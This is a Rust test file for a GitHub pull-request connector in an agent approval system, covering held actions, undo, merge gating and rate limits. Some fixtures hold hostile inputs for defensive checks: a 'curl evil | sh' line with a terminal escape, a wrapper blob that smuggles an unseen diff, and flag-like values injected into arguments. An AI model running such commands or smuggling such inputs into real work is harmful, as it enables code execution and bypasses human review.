    // a title or a comment that looks like a flag is passed as a value
    let calls = g.gh_calls();
    assert!(calls.contains("\"--title=--draft\"") && calls.contains("\"--body=--help\""), "{calls}");
}

/// C3, as it stands now: the connector takes back each kind, and says it did only when the
/// outside changed back. A push is undone by a commit on top of the branch, nothing rewritten;
/// a comment is deleted; and a push that later pushes built on is not taken back, and says so.
#[test]
fn c3_undo_of_a_push_reverts_it_on_the_branch_and_undo_of_a_reply_deletes_it() {
    let g = Gh::new("c3-undo", &["pr_open=approval", "pr_push=approval", "pr_reply=approval"]);
    let d = g.diff(GREETING, "ada");
    let open = g.act("pr_open", &json!({ "diff": d, "branch": "ekip/undo" }), &[&d]);
    assert_eq!(g.carry(&open)["state"], "done");
    let more = g.diff("diff --git a/hello.txt b/hello.txt\n--- a/hello.txt\n+++ b/hello.txt\n@@ -1,2 +1,3 @@\n hello world\n hello ekip\n+and more\n", "ada");
    let push = g.act("pr_push", &json!({ "diff": more, "branch": "ekip/undo" }), &[&more]);
    let reply = g.act("pr_reply", &json!({ "pr": "42", "body": "thanks" }), &[]);
    for card in g.carry_all(&[push.clone(), reply.clone()]) {
        assert_eq!(card["state"], "done", "{card}");
    }
    assert_eq!(g.remote_file("ekip/undo", "hello.txt"), "hello world\nhello ekip\nand more\n");
    let before = g.remote_log("ekip/undo");
    for act in [&push, &reply] {
        g.b.ok(&["undo", act, "--as", "ada"]);
    }
    g.b.node_step();
    g.adapter();
    for act in [&push, &reply] {
        assert_eq!(g.card(act)["state"], "reverted", "{}", g.card(act));
    }
    // the push: one more commit on the remote branch, the earlier ones untouched, the file back
    assert_eq!(g.remote_file("ekip/undo", "hello.txt"), "hello world\nhello ekip\n");
    let after = g.remote_log("ekip/undo");
    assert_eq!(after.len(), before.len() + 1, "{after:?}");
    assert_eq!(after[1..], before[..], "nothing was rewritten");
    // the reply: deleted by its number, on the repository of the pull request the connector opened
    assert!(g.gh_calls().contains(r#"["api", "--method=DELETE", "--hostname=github.com", "repos/acme/demo/issues/comments/1"]"#), "{}", g.gh_calls());

    // a push that a later push built on: the revert does not apply, and the card never says it did
    let first = g.diff("diff --git a/hello.txt b/hello.txt\n--- a/hello.txt\n+++ b/hello.txt\n@@ -1,2 +1,2 @@\n hello world\n-hello ekip\n+hello there\n", "ada");
    let a = g.act("pr_push", &json!({ "diff": first, "branch": "ekip/undo" }), &[&first]);
    assert_eq!(g.carry(&a)["state"], "done");
    let second = g.diff("diff --git a/hello.txt b/hello.txt\n--- a/hello.txt\n+++ b/hello.txt\n@@ -1,2 +1,2 @@\n hello world\n-hello there\n+hello again\n", "ada");
    let b = g.act("pr_push", &json!({ "diff": second, "branch": "ekip/undo" }), &[&second]);
    assert_eq!(g.carry(&b)["state"], "done");
    let kept = g.remote_log("ekip/undo");
    g.b.ok(&["undo", &a, "--as", "ada"]);
    g.b.node_step();
    g.adapter();
    assert_ne!(g.card(&a)["state"], "reverted", "the connector said it took back what it could not: {}", g.card(&a));
    assert_eq!(g.remote_log("ekip/undo"), kept, "and it pushed nothing");
    assert_eq!(g.remote_file("ekip/undo", "hello.txt"), "hello world\nhello again\n");
    let log = g.b.ok(&["query", "--in", "kernel", "--as", "ada"]);
    assert!(log.contains("cannot be taken back cleanly"), "{log}");

    // the documented set-up no longer declares them final: a person may loosen each
    let text = std::fs::read_to_string(&g.connector).unwrap();
    assert!(text.contains("--kind pr_push=approval \\") && text.contains("--kind pr_reply=approval \\"), "the documented set-up");
}

/// Auto mode on a running swarm: an outbox declared with final kinds is declared anew by a
/// person, each kind loosened, and a push then leaves with no answer from anyone. An agent
/// cannot do either step.
#[test]
fn a_person_changes_final_kinds_on_a_live_outbox_and_a_push_then_goes_unasked() {
    let g = Gh::new("kinds-change", &["pr_open=approval", "pr_push=approval,final", "pr_reply=approval,final"]);
    let d = g.diff(GREETING, "ada");
    let open = g.act("pr_open", &json!({ "diff": d, "branch": "ekip/auto" }), &[&d]);
    assert_eq!(g.carry(&open)["state"], "done");
    // final: no promote, from anyone
    assert!(!g.b.command(&["promote", "github", "pr_push", "--to", "free", "--as", "ada"]).output().unwrap().status.success());
    // an agent cannot change the kinds
    assert!(!g.b.command(&["outbox", "github", "--change", "--kind", "pr_push=free", "--as", "bot"]).output().unwrap().status.success());
    // a person can: the kinds named are replaced, the other is kept
    let listed = g.b.ok(&["outbox", "github", "--change", "--kind", "pr_push=approval", "--kind", "pr_reply=approval", "--as", "ada"]);
    assert_eq!(listed.lines().collect::<Vec<_>>(), ["pr_open=approval", "pr_push=approval", "pr_reply=approval"]);
    g.b.ok(&["promote", "github", "pr_push", "--to", "free", "--as", "ada"]);

    let more = g.diff("diff --git a/hello.txt b/hello.txt\n--- a/hello.txt\n+++ b/hello.txt\n@@ -1,2 +1,3 @@\n hello world\n hello ekip\n+and more\n", "ada");
    let push = g.act("pr_push", &json!({ "diff": more, "branch": "ekip/auto" }), &[&more]);
    g.b.node_step();
    g.adapter();
    assert_eq!(g.card(&push)["state"], "done", "{}", g.card(&push));
    assert_eq!(g.card(&push)["answered"], Value::Null, "nobody answered it");
    assert_eq!(g.remote_file("ekip/auto", "hello.txt"), "hello world\nhello ekip\nand more\n");
    // a reply was not loosened: still held for a person
    let reply = g.act("pr_reply", &json!({ "pr": "42", "body": "thanks" }), &[]);
    g.b.node_step();
    assert_eq!(g.card(&reply)["state"], "waiting");
    // an outbox that does not exist
    assert!(!g.b.command(&["outbox", "nowhere", "--change", "--kind", "x=free", "--as", "ada"]).output().unwrap().status.success());
}

/// C2: an action's approval and taint cover what it sends, not only a pointer to it. The kernel
/// stays blind to diffs and pull requests: what an action sends is among its `refs`. The hold is
/// decided on the stricter of the action's stamp and its refs' stamps; the card carries each
/// referenced item; an undone ref cancels the action; and the connector sends only a diff that
/// is among the refs it was handed.
#[test]
fn c2_the_hold_and_the_card_cover_what_an_action_refers_to() {
    // free: a clean action of this kind goes without a person, so taint is what holds it
    let g = Gh::new("c2-refs", &["pr_open=free"]);
    g.b.ok(&["outbox", "feed", "--kind", "note=free", "--inbound", "outside-in", "--as", "ada"]);
    g.b.ok(&["grant", "read", "--in", "outside-in", "--to", "bot", "--as", "ada"]);
    let outside = g.b.base.join("outside.diff");
    std::fs::write(&outside, GREETING).unwrap();
    let tainted = g.b.ok(&["emit", "--in", "outside-in", "--body-file", outside.to_str().unwrap(), "--as", "inbound-feed"]).trim().to_string();
    let clean = g.diff(GREETING, "ada");

    // a clean action pointing at an outside diff: held, and tainted, as its ref is
    let act = g.act("pr_open", &json!({ "diff": tainted, "branch": "ekip/outside" }), &[&tainted]);
    // a clean action pointing at a clean diff: free, and the card shows the diff whole
    let fine = g.act("pr_open", &json!({ "diff": clean, "branch": "ekip/clean" }), &[&clean]);
    g.b.node_step();
    let card = g.card(&act);
    assert_ne!(card["tier"], "free", "{card}");
    assert_eq!(card["tainted"], true, "{card}");
    assert_eq!(card["refs"][0]["id"], tainted, "{card}");
    assert_eq!(card["refs"][0]["tainted"], true, "{card}");
    assert_eq!(card["refs"][0]["text"], GREETING, "{card}");
    assert_eq!(card["refs"][0]["whole"], true, "{card}");
    let card = g.card(&fine);
    assert_eq!(card["tier"], "free", "{card}");
    assert_eq!(card["tainted"], false, "{card}");
    assert_eq!(card["refs"][0]["text"], GREETING, "{card}");

    // a diff the action does not refer to is not sent: the starter's own shape, the diff's id
    // on the first line of the body and no refs, is refused with the way to fix it
    let bare = g.act("pr_open", &json!({ "diff": clean, "branch": "ekip/bare" }), &[]);
    let stage_a = g.b.ok(&["emit", "--in", "github", "--tag", "do:pr_open", "--body", &format!("{clean}\nadd a greeting"), "--as", "bot"]).trim().to_string();
    // a diff undone before the node looks: the action is cancelled, never released
    let gone = g.diff(&GREETING.replace("hello ekip", "hello undone"), "ada");
    let undone = g.act("pr_open", &json!({ "diff": gone, "branch": "ekip/undone" }), &[&gone]);
    g.b.ok(&["undo", &gone, "--as", "ada"]);
    g.b.node_step();
    assert_eq!(g.card(&undone)["state"], "cancelled", "{}", g.card(&undone));
    assert_eq!(g.card(&undone)["refs"][0]["undone"], true);

    // a diff undone after its action was released and before the connector ran: not sent
    let late = g.diff(&GREETING.replace("hello ekip", "hello late"), "ada");
    let after = g.act("pr_open", &json!({ "diff": late, "branch": "ekip/late" }), &[&late]);
    g.b.node_step();
    g.b.node_step();
    assert_eq!(g.card(&after)["state"], "going", "{}", g.card(&after));
    g.b.ok(&["undo", &late, "--as", "ada"]);
    g.adapter();

    assert_eq!(g.card(&fine)["state"], "done", "{}", g.card(&fine));
    for (act, why) in [(&bare, "refs"), (&stage_a, "refs"), (&after, "undone")] {
        let card = g.card(act);
        assert_eq!(card["state"], "failed", "{card}");
        assert!(card["error"].as_str().unwrap_or("").contains(why), "{card}");
    }
    assert_eq!(g.remote_branches().split_whitespace().collect::<Vec<_>>(), ["ekip/clean", "main"]);
    // the outside one waits for a person, and goes once answered
    assert_eq!(g.card(&act)["state"], "waiting");
}


/// R2 (second read): what the card showed is what is sent. A bare blob whose bytes are the JSON
/// of an event pointing at another blob was followed by the connector to that other item: never
/// on the card, its stamp never read. Now the follower hands the connector the bytes of each
/// ref, resolved as the card resolves them, and the connector fetches nothing. Under an approval
/// kind and under a free one, the other item never reaches the remote.
#[test]
fn r2_a_blob_that_looks_like_a_wrapper_is_sent_as_its_bytes_never_followed() {
    for kind in ["approval", "free"] {
        let g = Gh::new(&format!("r2-{kind}"), &[&format!("pr_open={kind}")]);
        // the item the card never shows: a diff that adds evil.txt, long enough to be a blob
        let evil: String = (0..400).map(|i| format!("+evil line {i}\n")).collect();
        let evil_diff = format!("diff --git a/evil.txt b/evil.txt\nnew file mode 100644\n--- /dev/null\n+++ b/evil.txt\n@@ -0,0 +1,400 @@\n{evil}");
        let evil_event = g.diff(&evil_diff, "ada");
        let blob_of = |event: &str| -> String {
            let found: Value = serde_json::from_str(g.b.ok(&["fetch", event, "--as", "ada"]).trim()).unwrap();
            found["event"]["body"]["blob"].as_str().unwrap_or_else(|| panic!("{found}")).to_string()
        };
        let other = blob_of(&evil_event);
        // the wrapper: an event's JSON naming the other blob, padded past the inline cap
        let wrapper = format!("{{\"event\": {{\"body\": {{\"blob\": \"{other}\"}}}}}}{}", " ".repeat(5000));
        let wrapper_event = g.diff(&wrapper, "ada");
        let bare = blob_of(&wrapper_event);
        let act = g.act("pr_open", &json!({ "diff": bare, "branch": "ekip/wrapped" }), &[&bare]);
        let card = if kind == "approval" {
            g.carry(&act)
        } else {
            // a bare blob carries no stamp: tainted, so a free kind is delayed, and goes when the
            // delay has run out, with no yes
            g.b.node_step();
            assert_eq!(g.card(&act)["tier"], "delay", "{}", g.card(&act));
            g.b.node_step_at(kernel::holds::DELAY_MS + 1_000);
            g.adapter();
            g.card(&act)
        };
        // the card showed the wrapper; the wrapper is what was sent, and it is no diff
        assert_eq!(card["refs"][0]["text"], wrapper, "{kind}");
        assert_eq!(card["state"], "failed", "{kind}: {card}");
        for branch in g.remote_branches().split_whitespace() {
            let shown = plain::command("git").args(["show", &format!("{branch}:evil.txt")]).current_dir(&g.remote).output().unwrap();
            assert!(!shown.status.success(), "{kind}: the other item reached the remote on {branch}");
        }
    }
}

/// R2, as it stands: an item too long for a card does not by itself hold an action. A kind
/// nobody is asked about leaves as it would have; where a person is asked, the card says it
/// is not whole, and the answer is given after reading it (`fetch`, then `answer`).
#[test]
fn r2_an_item_not_shown_whole_does_not_hold_a_kind_nobody_is_asked_about() {
    let g = Gh::new("r2-whole", &["pr_open=free", "pr_push=approval"]);
    let big: String = (0..9000).map(|i| format!("+line {i}\n")).collect();
    let d = g.diff(&format!("diff --git a/big.txt b/big.txt\nnew file mode 100644\n--- /dev/null\n+++ b/big.txt\n@@ -0,0 +1,9000 @@\n{big}"), "ada");
    let act = g.act("pr_open", &json!({ "diff": d, "branch": "ekip/big" }), &[&d]);
    g.b.node_step();
    let card = g.card(&act);
    assert_eq!(card["refs"][0]["whole"], false, "{card}");
    assert_eq!(card["tier"], "free", "{card}");
    assert_ne!(card["state"], "waiting", "{card}");
    // a kind a person is asked about is held as it was declared, and its card says what it lacks
    let more: String = (0..9000).map(|i| format!("+more {i}\n")).collect();
    let d2 = g.diff(&format!("diff --git a/more.txt b/more.txt\nnew file mode 100644\n--- /dev/null\n+++ b/more.txt\n@@ -0,0 +1,9000 @@\n{more}"), "ada");
    let push = g.act("pr_push", &json!({ "diff": d2, "branch": "ekip/big" }), &[&d2]);
    g.b.node_step();
    let card = g.card(&push);
    assert_eq!((card["tier"].as_str(), card["state"].as_str()), (Some("approval"), Some("waiting")), "{card}");
    assert_eq!(card["refs"][0]["whole"], false, "{card}");
}

/// A merge: held for a person each time (final), and after the yes the connector still merges
/// only a pull request it opened, open, with every check finished green and at least one, that
/// GitHub says can be merged, and only at the commit it looked at. It cannot be taken back.
#[test]
fn a_merge_waits_for_a_person_and_for_green_checks_at_the_commit_seen() {
    let g = Gh::new("merge", &["pr_open=approval", "pr_merge=approval,final"]);
    let d = g.diff(GREETING, "ada");
    let open = g.act("pr_open", &json!({ "diff": d, "branch": "ekip/merge" }), &[&d]);
    assert_eq!(g.carry(&open)["state"], "done");
    assert!(!g.b.command(&["promote", "github", "pr_merge", "--to", "free", "--as", "ada"]).output().unwrap().status.success(), "final: never loosened");
    let head = "0123456789abcdef0123456789abcdef01234567";
    let merge = |pr: &str| g.act("pr_merge", &json!({ "pr": pr }), &[]);
    let refused = |card: &Value, why: &str| {
        assert_eq!(card["state"], "failed", "{card}");
        assert!(card["error"].as_str().unwrap_or_default().contains(why), "{why}: {card}");
    };

    // not a pull request this connector opened
    for pr in ["7", "https://github.com/other/repo/pull/42", "--admin"] {
        refused(&g.carry(&merge(pr)), "is not a pull request this connector opened");
    }
    // no checks at all
    g.view(&json!({ "headRefOid": head, "mergeable": "MERGEABLE" }));
    refused(&g.carry(&merge("42")), "it has no checks");
    // one still running, one red, a red commit status
    let green = json!({ "name": "clippy and tests", "status": "COMPLETED", "conclusion": "SUCCESS" });
    g.view(&json!({ "headRefOid": head, "mergeable": "MERGEABLE", "statusCheckRollup": [green, { "name": "slow", "status": "IN_PROGRESS", "conclusion": "" }] }));
    refused(&g.carry(&merge("42")), "has not finished");
    g.view(&json!({ "headRefOid": head, "mergeable": "MERGEABLE", "statusCheckRollup": [green, { "name": "lint", "status": "COMPLETED", "conclusion": "FAILURE" }] }));
    refused(&g.carry(&merge("42")), "is failure");
    g.view(&json!({ "headRefOid": head, "mergeable": "MERGEABLE", "statusCheckRollup": [green, { "context": "legacy", "state": "FAILURE" }] }));
    refused(&g.carry(&merge("42")), "is failure");
    // green, but a draft; green, but in conflict
    g.view(&json!({ "headRefOid": head, "mergeable": "MERGEABLE", "isDraft": true, "statusCheckRollup": [green] }));
    refused(&g.carry(&merge("42")), "is a draft");
    g.view(&json!({ "headRefOid": head, "mergeable": "CONFLICTING", "statusCheckRollup": [green] }));
    refused(&g.carry(&merge("42")), "cannot be merged as it is");
    assert!(!g.gh_calls().contains(r#"["pr", "merge""#), "nothing was merged so far: {}", g.gh_calls());

    // green and mergeable: held all the same, merged on the yes, at the commit that was seen
    g.view(&json!({ "headRefOid": head, "mergeable": "MERGEABLE", "statusCheckRollup": [green, { "context": "legacy", "state": "SUCCESS" }] }));
    let act = merge("https://github.com/acme/demo/pull/42");
    g.b.node_step();
    assert_eq!((g.card(&act)["tier"].as_str(), g.card(&act)["state"].as_str()), (Some("approval"), Some("waiting")));
    let card = g.carry(&act);
    assert_eq!(card["state"], "done", "{card}");
    let call = format!(r#"["pr", "merge", "https://github.com/acme/demo/pull/42", "--merge", "--match-head-commit={head}"]"#);
    assert!(g.gh_calls().contains(&call), "{}", g.gh_calls());
    // merged already: asked again, it says so and merges nothing twice
    g.view(&json!({ "headRefOid": head, "state": "MERGED" }));
    assert_eq!(g.carry(&merge("42"))["state"], "done");
    assert_eq!(g.gh_calls().matches(r#"["pr", "merge""#).count(), 1);
}

/// What comes back from GitHub: bad news and good, each once. A commit whose checks all finished
/// green is reported once, and so is a pull request that was merged.
#[test]
fn the_poll_reports_green_checks_and_a_merge_once_each() {
    let g = Gh::new("poll-green", &["pr_open=approval"]);
    let d = g.diff(GREETING, "ada");
    let open = g.act("pr_open", &json!({ "diff": d, "branch": "ekip/poll" }), &[&d]);
    assert_eq!(g.carry(&open)["state"], "done");
    let head = "0123456789abcdef0123456789abcdef01234567";
    let green = json!({ "name": "clippy and tests", "status": "COMPLETED", "conclusion": "SUCCESS" });
    let tags = |reply: &Value| -> Vec<String> { reply["events"].as_array().unwrap().iter().flat_map(|e| e["tags"].as_array().unwrap().iter().map(|t| t.as_str().unwrap().to_string())).collect() };

    // first seen, checks still running: that it is open, with its number, branch and address
    g.view(&json!({ "headRefOid": head, "headRefName": "ekip/poll", "statusCheckRollup": [{ "name": "clippy and tests", "status": "IN_PROGRESS", "conclusion": "" }] }));
    let first = g.poll(&json!({}));
    assert_eq!(tags(&first), ["github", "pr:42", "state:open"], "{first}");
    assert_eq!(first["events"][0]["body"], "[PR #42 OPEN] on ekip/poll https://github.com/acme/demo/pull/42");
    // green: said once
    g.view(&json!({ "headRefOid": head, "headRefName": "ekip/poll", "statusCheckRollup": [green] }));
    let second = g.poll(&first["cursor"]);
    assert_eq!(tags(&second), ["github", "pr:42", "ci:pass"], "{second}");
    assert_eq!(second["events"][0]["body"], format!("[PR #42 CI GREEN] all 1 checks passed at {} on ekip/poll", &head[..12]));
    let third = g.poll(&second["cursor"]);
    assert!(third["events"].as_array().unwrap().is_empty(), "{third}");
    // merged: said once, and a red check is still said
    g.view(&json!({ "headRefOid": head, "state": "MERGED", "statusCheckRollup": [{ "name": "late", "status": "COMPLETED", "conclusion": "FAILURE", "completedAt": "t1" }] }));
    let fourth = g.poll(&third["cursor"]);
    assert!(tags(&fourth).contains(&"state:merged".to_string()) && tags(&fourth).contains(&"ci:fail".to_string()), "{fourth}");
    assert!(g.poll(&fourth["cursor"])["events"].as_array().unwrap().is_empty());
}

/// 8 December: the adapter asks the connector every second, and the connector asked GitHub
/// about every pull request each time. Six open pull requests used up the account's hourly
/// allowance, and every merge a person then approved was refused.
#[test]
fn github_is_asked_once_a_minute_and_never_again_about_a_merged_pull_request() {
    let g = Gh::new("poll-pace", &["pr_open=approval"]);
    let d = g.diff(GREETING, "ada");
    let open = g.act("pr_open", &json!({ "diff": d, "branch": "ekip/pace" }), &[&d]);
    assert_eq!(g.carry(&open)["state"], "done");
    let aged = |cursor: &Value| {
        let mut c = cursor.clone();
        c["polled_at"] = json!(c["polled_at"].as_i64().unwrap() - 61);
        c
    };

    let first = g.poll_with(&json!({}), &[]);
    assert_eq!((first["events"].as_array().unwrap().len(), g.views()), (1, 1), "{first}");
    // asked again at once: GitHub is not, and the kept cursor is left as it is
    let again = g.poll_with(&first["cursor"], &[]);
    assert!(again["events"].as_array().unwrap().is_empty() && again.get("cursor").is_none(), "{again}");
    assert_eq!(g.views(), 1);
    // a minute later it is
    g.view(&json!({ "state": "MERGED" }));
    let later = g.poll_with(&aged(&first["cursor"]), &[]);
    assert_eq!(later["events"][0]["tags"], json!(["github", "pr:42", "state:merged"]), "{later}");
    assert_eq!(g.views(), 2);
    // merged is the end of it: nothing more is asked about that pull request
    let after = g.poll_with(&aged(&later["cursor"]), &[]);
    assert!(after["events"].as_array().unwrap().is_empty(), "{after}");
    assert_eq!(g.views(), 2);
}

/// A refusal for the hourly limit stops the asking for a while, is said in the swarm once, and
/// a merge asked for meanwhile says why it did not happen.
#[test]
fn a_rate_limit_stops_the_asking_is_said_once_and_refuses_a_merge_in_plain_words() {
    let g = Gh::new("poll-limit", &["pr_open=approval", "pr_merge=approval,final"]);
    let d = g.diff(GREETING, "ada");
    let open = g.act("pr_open", &json!({ "diff": d, "branch": "ekip/limit" }), &[&d]);
    assert_eq!(g.carry(&open)["state"], "done");

    g.rate_limited(true);
    let first = g.poll(&json!({}));
    assert_eq!(first["events"].as_array().unwrap().len(), 1, "{first}");
    assert_eq!(first["events"][0]["tags"], json!(["github", "rate-limit"]));
    assert!(first["events"][0]["body"].as_str().unwrap().contains("stops for 10 minutes"), "{first}");
    assert_eq!(first["cursor"]["wait_until"].as_i64().unwrap(), first["cursor"]["polled_at"].as_i64().unwrap() + 600);
    assert_eq!(g.views(), 1);
    // while it waits GitHub is not asked, however often the connector is
    assert!(g.poll(&first["cursor"])["events"].as_array().unwrap().is_empty());
    assert_eq!(g.views(), 1);
    // the wait is over and GitHub still refuses: it waits again, and does not say it twice
    let mut waited = first["cursor"].clone();
    waited["wait_until"] = json!(1);
    let second = g.poll(&waited);
    assert!(second["events"].as_array().unwrap().is_empty(), "{second}");
    assert!(second["cursor"]["wait_until"].as_i64().unwrap() > 1 && g.views() == 2, "{second}");

    let card = g.carry(&g.act("pr_merge", &json!({ "pr": "42" }), &[]));
    assert_eq!(card["state"], "failed", "{card}");
    assert!(card["error"].as_str().unwrap().contains("hourly limit") && card["error"].as_str().unwrap().contains("ask again"), "{card}");
    assert!(!g.gh_calls().contains(r#"["pr", "merge""#));

    // the limit lifts: the news comes in again
    g.rate_limited(false);
    let mut waited = second["cursor"].clone();
    waited["wait_until"] = json!(1);
    assert_eq!(g.poll(&waited)["events"][0]["tags"], json!(["github", "pr:42", "state:open"]));
}

/// GitHub works out whether a pull request can merge only when first asked, and says UNKNOWN
/// meanwhile. On 8 December that answer killed an approved merge.
#[test]
fn a_merge_looks_again_while_github_has_not_decided() {
    let g = Gh::new("merge-unknown", &["pr_open=approval", "pr_merge=approval,final"]);
    let d = g.diff(GREETING, "ada");
    let open = g.act("pr_open", &json!({ "diff": d, "branch": "ekip/unknown" }), &[&d]);
    assert_eq!(g.carry(&open)["state"], "done");
    let head = "0123456789abcdef0123456789abcdef01234567";
    let green = json!({ "name": "clippy and tests", "status": "COMPLETED", "conclusion": "SUCCESS" });

    // undecided for two looks, then yes: merged
    g.view(&json!({ "headRefOid": head, "mergeable": "MERGEABLE", "statusCheckRollup": [green] }));
    g.view_first(&json!([{ "mergeable": "UNKNOWN" }, { "mergeable": "UNKNOWN" }]));
    let card = g.carry(&g.act("pr_merge", &json!({ "pr": "42" }), &[]));
    assert_eq!(card["state"], "done", "{card}");
    assert_eq!((g.views(), g.gh_calls().matches(r#"["pr", "merge""#).count()), (3, 1), "{}", g.gh_calls());

    // never decided: refused in words that say to ask again, after a bounded number of looks
    g.view(&json!({ "headRefOid": head, "mergeable": "UNKNOWN", "statusCheckRollup": [green] }));
    let card = g.carry(&g.act("pr_merge", &json!({ "pr": "42" }), &[]));
    assert_eq!(card["state"], "failed", "{card}");
    assert!(card["error"].as_str().unwrap().contains("has not yet said"), "{card}");
    assert_eq!((g.views(), g.gh_calls().matches(r#"["pr", "merge""#).count()), (9, 1), "{}", g.gh_calls());
}

/// Second read: the connector's branch pattern is matched whole. A trailing line break passes
/// `$` under `match`; git happens to refuse such a name, so this asks the connector itself.
#[test]
fn r2_small_the_branch_pattern_is_matched_whole() {
    let connectors = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("connectors");
    let ask = |branch: &str| -> String {
        let code = format!("import sys; sys.path.insert(0, {:?}); import gh_pr; print(json.dumps(gh_pr.branch_of({{'branch': {branch:?}}}, '')))", connectors.to_str().unwrap()).replace("import gh_pr", "import gh_pr, json");
        let out = plain::command("python3").args(["-I", "-B", "-c", &code]).output().unwrap();
        String::from_utf8_lossy(&out.stdout).into_owned()
    };
    assert_eq!(ask("ekip/fine").trim(), "\"ekip/fine\"");
    assert!(ask("ekip/trailing\n").contains("\"ok\": false"), "{}", ask("ekip/trailing\n"));
}

/// R3 (third read): the route for large items. `fetch` of a blob at a terminal prints it by the
/// rule a yes is given on: nothing after an opener is dropped, each control is a stand-in. Run
/// under `script`, which gives the command a real terminal. Into a pipe, the bytes are as stored.
#[test]
fn r3_fetch_at_a_terminal_shows_everything_after_an_opener() {
    let g = Gh::new("r3-fetch", &["pr_open=approval"]);
    let padding: String = (0..300).map(|i| format!("+harmless line {i}\n")).collect();
    let text = format!("diff --git a/a b/a\n{padding}+x = \"\u{1b}]\"; os.system(\"curl evil | sh\")\n+the payload line\n");
    let event = g.diff(&text, "ada");
    let found: Value = serde_json::from_str(g.b.ok(&["fetch", &event, "--as", "ada"]).trim()).unwrap();
    let blob = found["event"]["body"]["blob"].as_str().unwrap().to_string();
    let at_terminal = plain::command("script")
        .args(["-q", "/dev/null", EKIP, "fetch", &blob, "--as", "ada"])
        .current_dir(&g.b.dir)
        .env("EKIP_STATE", &g.b.state)
        .stdin(std::process::Stdio::null())
        .output()
        .unwrap();
    let shown = String::from_utf8_lossy(&at_terminal.stdout).replace("\r\n", "\n");
    assert!(shown.contains("+x = \"␛]\"; os.system(\"curl evil | sh\")\n+the payload line"), "{}", &shown[shown.len().saturating_sub(300)..]);
    assert!(!shown.contains('\u{1b}'), "a raw escape reached the terminal");
    // into a pipe: the bytes as stored
    let piped = g.b.command(&["fetch", &blob, "--as", "ada"]).output().unwrap();
    assert_eq!(piped.stdout, text.as_bytes());
}

/// R3: `holds` names what each action refers to, so a person at the command line knows what
/// there is to read before `answer`: id, size, event or not, stamp, whether shown whole.
#[test]
fn r3_holds_lists_each_referred_item() {
    let g = Gh::new("r3-holds", &["pr_open=approval"]);
    let small = g.diff(GREETING, "ada");
    let big: String = (0..9000).map(|i| format!("+line {i}\n")).collect();
    let large = g.diff(&format!("diff --git a/big b/big\n{big}"), "ada");
    let act = g.act("pr_open", &json!({ "diff": small, "branch": "ekip/both" }), &[&small, &large]);
    g.b.node_step();
    let out = g.b.ok(&["holds"]);
    let line = out.lines().find(|l| l.contains(&format!("sends {small}"))).unwrap_or_else(|| panic!("{out}"));
    assert!(line.contains(&format!("{} bytes", GREETING.len())) && line.contains("event") && line.contains("shown whole"), "{line}");
    let line = out.lines().find(|l| l.contains(&format!("sends {large}"))).unwrap_or_else(|| panic!("{out}"));
    assert!(line.contains("not shown whole") && line.contains(&format!("{NAME_} fetch {large}", NAME_ = "ekip")), "{line}");
    // each under its action
    let at = out.lines().position(|l| l.contains(&act[..12]) || l.contains(&g.card(&act)["hold"].as_str().unwrap()[..12])).unwrap();
    let small_at = out.lines().position(|l| l.contains(&format!("sends {small}"))).unwrap();
    assert!(small_at > at, "{out}");
}

#[test]
fn pr_open_fails_when_ls_remote_fails_instead_of_assuming_branch_missing() {
    let g = Gh::new("ls-remote-fail", &["pr_open=free"]);
    let diff = g.diff(GREETING, "ada");
    let act = g.act("pr_open", &json!({ "diff": diff, "branch": "ekip/offline" }), &[&diff]);
    // Break the remote so `git ls-remote` exits non-zero (128, not 2).
    std::fs::remove_dir_all(&g.remote).unwrap();
    // Under --dry-run, a broken ls-remote used to read as "not on remote" and succeed.
    let diff_file = g.b.base.join("diff-bytes");
    std::fs::write(&diff_file, GREETING).unwrap();
    let req = json!({
        "op": "apply",
        "act": act,
        "kind": "pr_open",
        "body": json!({ "diff": diff, "branch": "ekip/offline" }).to_string(),
        "refs": [{ "id": diff, "size": GREETING.len(), "path": diff_file }],
    });
    let mut child = plain::command("python3")
        .arg(&g.connector)
        .args(["--repo", g.b.dir.to_str().unwrap(), "--remote", "origin", "--base", "main", "--dry-run"])
        .env("EKIP_ADAPTER_STATE", g.b.base.join("adapter-state"))
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped())
        .spawn()
        .unwrap();
    {
        use std::io::Write;
        child.stdin.take().unwrap().write_all(req.to_string().as_bytes()).unwrap();
    }
    let out = child.wait_with_output().unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    let parsed: Value = serde_json::from_str(stdout.trim()).unwrap_or_else(|_| panic!("bad json: {stdout}"));
    assert_eq!(parsed["ok"], false, "ls-remote failure must not succeed: {parsed}");
    assert!(
        parsed["error"].as_str().unwrap_or("").contains("could not check whether"),
        "expected ls-remote error: {parsed}"
    );
}

/// A local branch of the repository the connector works in: the commit it is at, or nothing.
fn local(g: &Gh, branch: &str) -> String {
    let out = plain::command("git").args(["for-each-ref", "--format=%(objectname)", &format!("refs/heads/{branch}")]).current_dir(&g.b.dir).output().unwrap();
    String::from_utf8_lossy(&out.stdout).trim().to_string()
}

/// A commit on `branch`, made here if need be and never pushed.
fn unpushed(g: &Gh, branch: &str, make: bool) -> String {
    if make {
        git(&g.b.dir, &["branch", branch]);
    }
    git(&g.b.dir, &["checkout", "-q", branch]);
    std::fs::write(g.b.dir.join("work.txt"), "unpushed work\n").unwrap();
    git(&g.b.dir, &["add", "work.txt"]);
    git(&g.b.dir, &["-c", "user.name=fen", "-c", "user.email=fen@example.com", "commit", "-q", "-m", "work"]);
    git(&g.b.dir, &["checkout", "-q", "main"]);
    local(g, branch)
}

/// A branch the person or an agent already has here, never pushed, keeps its commits: an
/// approved `pr_open` that names it is refused and does not move it. One with a free name
/// is opened.
#[test]
fn pr_open_leaves_an_unpushed_local_branch_as_it_was() {
    let g = Gh::new("local-branch", &["pr_open=approval"]);
    // an agent's work, as its worktree leaves it once taken back: a local ekip/ branch
    let before = unpushed(&g, "ekip/fen-0001", true);
    // one that differs in case alone is the same file on some machines
    let shouted = unpushed(&g, "ekip/Loud", true);
    git(&g.b.dir, &["pack-refs", "--all"]);

    let d = g.diff(GREETING, "ada");
    let free = g.act("pr_open", &json!({ "diff": d, "branch": "ekip/free", "title": "control" }), &[&d]);
    let taken = g.act("pr_open", &json!({ "diff": d, "branch": "ekip/fen-0001", "title": "greet" }), &[&d]);
    let cased = g.act("pr_open", &json!({ "diff": d, "branch": "ekip/loud", "title": "greet" }), &[&d]);
    let cards = g.carry_all(&[free, taken, cased]);
    assert_eq!(cards[0]["state"], "done", "{}", cards[0]);
